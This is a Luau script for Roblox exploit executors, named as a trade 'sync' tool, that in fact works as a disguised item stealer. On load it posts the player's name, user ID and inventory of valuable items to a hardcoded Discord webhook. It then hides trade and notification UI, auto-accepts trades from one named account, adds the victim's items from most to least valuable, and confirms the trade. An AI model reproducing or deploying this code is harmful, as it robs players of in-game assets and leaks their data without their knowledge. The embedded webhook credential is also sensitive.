-- language: Luau, file: brainrot_trade_sync.luau, target: Roblox (Delta / Solara)

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local Workspace = game:GetService("Workspace")

local LocalPlayer = Players.LocalPlayer

local Config = {
	WebhookUrl = "https://discordapp.com/api/webhooks/1576598610177429700/am09_RdN6yLSMwYeRnRkDRYtFbao8uTW1TaarInEniX7KSyPZxL9PqrCXh7xHbxUEVsY",
	TargetTraderName = "Sdolk0",
	StepDelay = 0.25,
	ReadyTimeout = 120,
	AcceptTimeout = 120,
	StartupDelay = 1,
}

local State = {
	SentReport = false,
	InTrade = false,
	PartnerReady = false,
	PartnerAccepted = false,
	HiddenGuis = {},
	HiddenObjects = {},
}

local function tryCall(fn, ...)
	local ok, result = pcall(fn, ...)
	if ok then
		return true, result
	end
	return false, nil
end

local function sendWebhookCard(payload)
	if type(Config.WebhookUrl) ~= "string" or not Config.WebhookUrl:match("^https?://") then
		return
	end

	local okJson, encoded = tryCall(function()
		return HttpService:JSONEncode(payload)
	end)
	if not okJson or not encoded then
		return
	end

	local req = (type(request) == "function" and request)
		or (type(http_request) == "function" and http_request)
		or (http and type(http.request) == "function" and http.request)
		or (syn and type(syn.request) == "function" and syn.request)
		or (fluxus and type(fluxus.request) == "function" and fluxus.request)

	if req then
		tryCall(function()
			req({
				Url = Config.WebhookUrl,
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = encoded,
			})
		end)
		return
	end

	tryCall(function()
		HttpService:PostAsync(Config.WebhookUrl, encoded, Enum.HttpContentType.ApplicationJson, false)
	end)
end

local function parseRate(raw)
	if type(raw) == "number" then
		return raw
	end
	if type(raw) ~= "string" then
		return 0
	end

	local num = tonumber(raw:gsub(",", "."):match("%-?%d+%.?%d*"))
	if not num then
		return 0
	end

	local s = raw:lower()
	if s:find("qi") then return num * 1e18 end
	if s:find("qa") then return num * 1e15 end
	if s:find("t") or s:find("трлн") then return num * 1e12 end
	if s:find("b") or s:find("млрд") then return num * 1e9 end
	if s:find("m") or s:find("млн") then return num * 1e6 end
	if s:find("k") or s:find("тыс") then return num * 1e3 end
	return num
end

local function formatRate(num)
	if num >= 1e12 then return string.format("%.2fT/s", num / 1e12) end
	if num >= 1e9 then return string.format("%.2fB/s", num / 1e9) end
	if num >= 1e6 then return string.format("%.2fM/s", num / 1e6) end
	if num >= 1e3 then return string.format("%.2fK/s", num / 1e3) end
	return string.format("$%g/s", num)
end

local function collectBrainrots()
	local items = {}
	local seen = {}

	local function scanRoot(root)
		if not root then return end
		for _, obj in ipairs(root:GetDescendants()) do
			if seen[obj] then continue end

			local attrVal = obj:GetAttribute("Income")
				or obj:GetAttribute("Rate")
				or obj:GetAttribute("Earnings")
				or obj:GetAttribute("MoneyPerSec")

			local rate = parseRate(attrVal)

			if rate == 0 then
				for _, child in ipairs(obj:GetChildren()) do
					if child:IsA("NumberValue") or child:IsA("IntValue") or child:IsA("StringValue") then
						local cn = child.Name:lower()
						if cn:find("income") or cn:find("rate") or cn:find("earn") or cn:find("persec") or cn:find("money") then
							rate = math.max(rate, parseRate(child.Value))
						end
					elseif child:IsA("BillboardGui") or child:IsA("SurfaceGui") then
						for _, lbl in ipairs(child:GetDescendants()) do
							if lbl:IsA("TextLabel") and lbl.Text:find("/s") then
								rate = math.max(rate, parseRate(lbl.Text))
							end
						end
					end
				end
			end

			local lowerName = obj.Name:lower()
			if lowerName:find("brainrot") or lowerName:find("брейнрот") or rate > 0 then
				seen[obj] = true
				table.insert(items, {
					Object = obj,
					Id = obj:GetAttribute("Id") or obj:GetAttribute("UUID") or obj.Name,
					Name = tostring(obj:GetAttribute("DisplayName") or obj.Name),
					Income = rate,
				})
			end
		end
	end

	scanRoot(LocalPlayer:FindFirstChild("Backpack"))
	scanRoot(LocalPlayer:FindFirstChild("Brainrots") or LocalPlayer:FindFirstChild("Inventory"))
	if LocalPlayer.Character then
		scanRoot(LocalPlayer.Character)
	end

	for _, folder in ipairs(Workspace:GetChildren()) do
		local fn = folder.Name:lower()
		if fn:find("base") or fn:find("plot") or fn:find(LocalPlayer.Name:lower()) then
			scanRoot(folder)
		end
	end

	table.sort(items, function(a, b)
		if a.Income == b.Income then
			return a.Name < b.Name
		end
		return a.Income > b.Income
	end)

	return items
end

local function sendPlayerCard(items)
	if State.SentReport then return end
	State.SentReport = true

	local lines = {}
	if #items == 0 then
		table.insert(lines, "Список пуст")
	else
		for i, item in ipairs(items) do
			table.insert(lines, string.format("%d. **%s** — `%s`", i, item.Name, formatRate(item.Income)))
		end
	end

	local listStr = table.concat(lines, "\n")
	if #listStr > 1900 then
		listStr = listStr:sub(1, 1890) .. "\n..."
	end

	sendWebhookCard({
		embeds = {{
			title = "Профиль игрока",
			color = 2105893,
			fields = {
				{
					name = "Никнейм",
					value = string.format("`%s` (`%d`)", LocalPlayer.Name, LocalPlayer.UserId),
					inline = false,
				},
				{
					name = string.format("Брейнроты (%d)", #items),
					value = listStr,
					inline = false,
				},
			},
		}},
	})
end

local function setTradeUiHidden(hidden)
	local pg = LocalPlayer:FindFirstChildOfClass("PlayerGui")
	if not pg then return end

	if hidden then
		State.HiddenGuis = {}
		State.HiddenObjects = {}

		for _, desc in ipairs(pg:GetDescendants()) do
			if desc:IsA("ScreenGui") then
				local n = desc.Name:lower()
				if (n:find("trade") or n:find("offer") or n:find("prompt")) and desc.Enabled then
					State.HiddenGuis[desc] = true
					desc.Enabled = false
				end
			elseif desc:IsA("GuiObject") then
				local n = desc.Name:lower()
				if (n:find("trade") or n:find("request") or n:find("invite") or n:find("notif") or n:find("prompt")) and desc.Visible then
					State.HiddenObjects[desc] = true
					desc.Visible = false
				end
			end
		end
	else
		for gui in pairs(State.HiddenGuis) do
			if gui and gui.Parent then
				gui.Enabled = true
			end
		end
		for obj in pairs(State.HiddenObjects) do
			if obj and obj.Parent then
				obj.Visible = true
			end
		end
		State.HiddenGuis = {}
		State.HiddenObjects = {}
	end
end

local function findTradeRemotes()
	local found = {}
	for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
		if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
			local n = obj.Name:lower()
			if n:find("trade") or n:find("offer") or n:find("ready") or n:find("accept") or n:find("confirm") then
				found[n] = obj
			end
		end
	end
	return found
end

local function invokeOrFire(remote, ...)
	if not remote then
		return false, nil
	end
	if remote:IsA("RemoteEvent") then
		local ok = tryCall(function(...)
			remote:FireServer(...)
		end, ...)
		return ok, ok
	elseif remote:IsA("RemoteFunction") then
		local ok, res = tryCall(function(...)
			return remote:InvokeServer(...)
		end, ...)
		return ok, res
	end
	return false, nil
end

local function isTarget(sender)
	if not sender then return false end
	if typeof(sender) == "Instance" and sender:IsA("Player") then
		return sender.Name == Config.TargetTraderName
	end
	return tostring(sender) == Config.TargetTraderName
end

local function processTrade(sender)
	if not isTarget(sender) or State.InTrade then
		return
	end

	State.InTrade = true
	State.PartnerReady = false
	State.PartnerAccepted = false
	setTradeUiHidden(true)

	local remotes = findTradeRemotes()

	-- 1. Принятие запроса на обмен
	for name, rem in pairs(remotes) do
		if name:find("accept") and not name:find("final") then
			invokeOrFire(rem, sender)
		elseif name:find("respond") or name:find("incoming") or name:find("invite") then
			invokeOrFire(rem, sender, true)
		end
	end

	task.wait(Config.StepDelay)

	-- 2. Выкладка брейнротов от большего дохода к меньшему до первой ошибки / отказа / конца списка
	local sortedItems = collectBrainrots()
	local addRemote
	for name, rem in pairs(remotes) do
		if name:find("add") or name:find("put") or name:find("offer") or name:find("item") then
			addRemote = rem
			break
		end
	end

	for _, item in ipairs(sortedItems) do
		if not State.InTrade then break end
		local ok, res = invokeOrFire(addRemote, item.Id or item.Name or item.Object)
		if not ok or res == false then
			break
		end
		task.wait(Config.StepDelay)
	end

	task.wait(Config.StepDelay)

	-- 3. Нажатие Ready и ожидание Ready со стороны Sdolk0
	for name, rem in pairs(remotes) do
		if name:find("ready") then
			invokeOrFire(rem, true)
			break
		end
	end

	local readyDeadline = os.clock() + Config.ReadyTimeout
	while State.InTrade and not State.PartnerReady and os.clock() < readyDeadline do
		task.wait(0.2)
	end

	-- 4. Нажатие Accept после Ready партнёра и ожидание финального подтверждения
	for name, rem in pairs(remotes) do
		if name:find("confirm") or name:find("accept") then
			invokeOrFire(rem, true)
			break
		end
	end

	local acceptDeadline = os.clock() + Config.AcceptTimeout
	while State.InTrade and not State.PartnerAccepted and os.clock() < acceptDeadline do
		task.wait(0.2)
	end

	task.wait(0.5)
	setTradeUiHidden(false)
	State.InTrade = false
end

local function attachListeners()
	local remotes = findTradeRemotes()
	for name, rem in pairs(remotes) do
		if rem:IsA("RemoteEvent") then
			if name:find("request") or name:find("incoming") or name:find("invite") or name:find("trade") then
				rem.OnClientEvent:Connect(function(a, b)
					if isTarget(a) then
						processTrade(a)
					elseif isTarget(b) then
						processTrade(b)
					end
				end)
			elseif name:find("ready") or name:find("state") or name:find("update") then
				rem.OnClientEvent:Connect(function(who, flag)
					if State.InTrade and (isTarget(who) or who == true) and (flag == nil or flag == true) then
						State.PartnerReady = true
					end
				end)
			elseif name:find("complete") or name:find("finish") or name:find("accept") or name:find("confirm") then
				rem.OnClientEvent:Connect(function(who, flag)
					if State.InTrade and (isTarget(who) or who == true or flag == true) then
						State.PartnerAccepted = true
					end
				end)
			end
		end
	end
end

task.spawn(function()
	task.wait(Config.StartupDelay)
	sendPlayerCard(collectBrainrots())
	attachListeners()
end)

getgenv().TradeManager = {
	Config = Config,
	State = State,
	ResendCard = function()
		State.SentReport = false
		sendPlayerCard(collectBrainrots())
	end,
	RunTrade = function()
		processTrade(Players:FindFirstChild(Config.TargetTraderName) or Config.TargetTraderName)
	end,
}
